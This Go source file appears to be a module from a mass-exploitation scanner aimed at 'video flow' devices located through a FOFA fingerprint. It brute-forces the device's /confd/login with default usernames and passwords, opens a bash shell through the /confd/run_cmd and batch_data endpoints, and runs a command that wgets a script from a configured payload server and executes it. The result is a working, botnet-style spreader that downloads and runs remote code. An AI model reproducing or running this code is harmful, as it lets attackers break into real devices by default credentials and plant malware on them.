package utils

import (
	"crypto/tls"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"scanner/config"
	"strings"
	"sync"
	"time"
)

type headerTransport struct {
	headers map[string]string
	base    http.RoundTripper
}

func (t *headerTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	for k, v := range t.headers {
		req.Header.Set(k, v)
	}
	return t.base.RoundTrip(req)
}

func tryLogin(target, username, password string) (*http.Client, error) {
	form := url.Values{}
	form.Set("user", username)
	form.Set("passwd", password)
	form.Set("_", "")

	resp, err := http.Post(fmt.Sprintf("%s/confd/login", target), "application/x-www-form-urlencoded; charset=UTF-8", strings.NewReader(form.Encode()))
	if err != nil {
		return nil, fmt.Errorf("post error: %w", err)
	}
	defer resp.Body.Close()

	data, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("read all error: %w", err)
	}

	body := strings.ReplaceAll(string(data), "\n", "")
	body = strings.ReplaceAll(body, "\r", "")

	if body == "{\"error\":\"Failed to login\"}" {
		return nil, fmt.Errorf("failed to login")
	}

	sess := strings.ReplaceAll(body, "\"", "")

	return &http.Client{
		Timeout: 5 * time.Second,
		Transport: &headerTransport{
			headers: map[string]string{
				"Cookie": fmt.Sprintf("sessionid=%s", sess),
			},
			base: &http.Transport{
				TLSClientConfig: &tls.Config{
					InsecureSkipVerify: true,
				},
			},
		},
	}, nil
}

func openShell(client *http.Client, target string) (string, error) {
	form := url.Values{}
	form.Set("_", "")
	form.Set("args", "")
	form.Set("comet_id", "main")
	form.Set("emulate", "true")
	form.Set("name", "bash")
	form.Set("th", "0")

	resp, err := client.Post(fmt.Sprintf("%s/confd/run_cmd", target), "application/x-www-form-urlencoded; charset=UTF-8", strings.NewReader(form.Encode()))
	if err != nil {
		return "", fmt.Errorf("run cmd post error: %w", err)
	}

	body, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if err != nil {
		return "", fmt.Errorf("run cmd body error: %w", err)
	}

	handle := strings.Trim(strings.TrimSpace(string(body)), "\"")

	form2 := url.Values{}
	form2.Set("_", "")
	form2.Set("handle", handle)

	resp, err = client.Post(fmt.Sprintf("%s/confd/batch_init_done", target), "application/x-www-form-urlencoded; charset=UTF-8", strings.NewReader(form2.Encode()))
	if err != nil {
		return "", fmt.Errorf("batch init done error: %w", err)
	}
	resp.Body.Close()

	time.Sleep(1 * time.Second)

	return handle, nil
}

func runCommand(client *http.Client, target, handle, cmd string) error {
	form := url.Values{}
	form.Set("_", "")
	form.Set("data", cmd)
	form.Set("handle", handle)

	resp, err := client.Post(fmt.Sprintf("%s/confd/batch_data", target), "application/x-www-form-urlencoded; charset=UTF-8", strings.NewReader(form.Encode()))
	if err != nil {
		return fmt.Errorf("batch data error: %w", err)
	}
	resp.Body.Close()

	time.Sleep(200 * time.Millisecond)

	form.Set("data", "\r")
	resp, err = client.Post(fmt.Sprintf("%s/confd/batch_data", target), "application/x-www-form-urlencoded; charset=UTF-8", strings.NewReader(form.Encode()))
	if err != nil {
		return fmt.Errorf("batch data error: %w", err)
	}
	resp.Body.Close()

	return nil
}

// fofa query: fid="TmRamIv7U6xnmPDBnAqkEA=="
func NewVideoFlow(wg *sync.WaitGroup, target string) {
	defer wg.Done()
	fmt.Printf("[+] foudn video flow: %s\n", target)

	var base string
	parts := strings.Split(target, ":")
	if parts[1] == "443" {
		base = fmt.Sprintf("https://%s", target)
	} else {
		base = fmt.Sprintf("http://%s", target)
	}

	usernames := []string{"admin", "user", "root"}
	passwords := []string{"admin", "password", "123456", "12345678", "root", "user"}

	for _, username := range usernames {
		for _, password := range passwords {
			client, err := tryLogin(base, username, password)
			if err != nil {
				continue
			}

			handle, err := openShell(client, base)
			if err != nil {
				return
			}

			fmt.Printf("[+] video flow handle id: %s\n", handle)

			command := fmt.Sprintf("rm -rf %s; wget http://%s/%s;sh %s videoflow;", config.Script, config.PayloadServer, config.Script, config.Script)
			err = runCommand(client, base, handle, command)
			if err != nil {
				return
			}

			fmt.Printf("[+] sent shell to video flow: %s\n", target)
			return
		}
	}
}
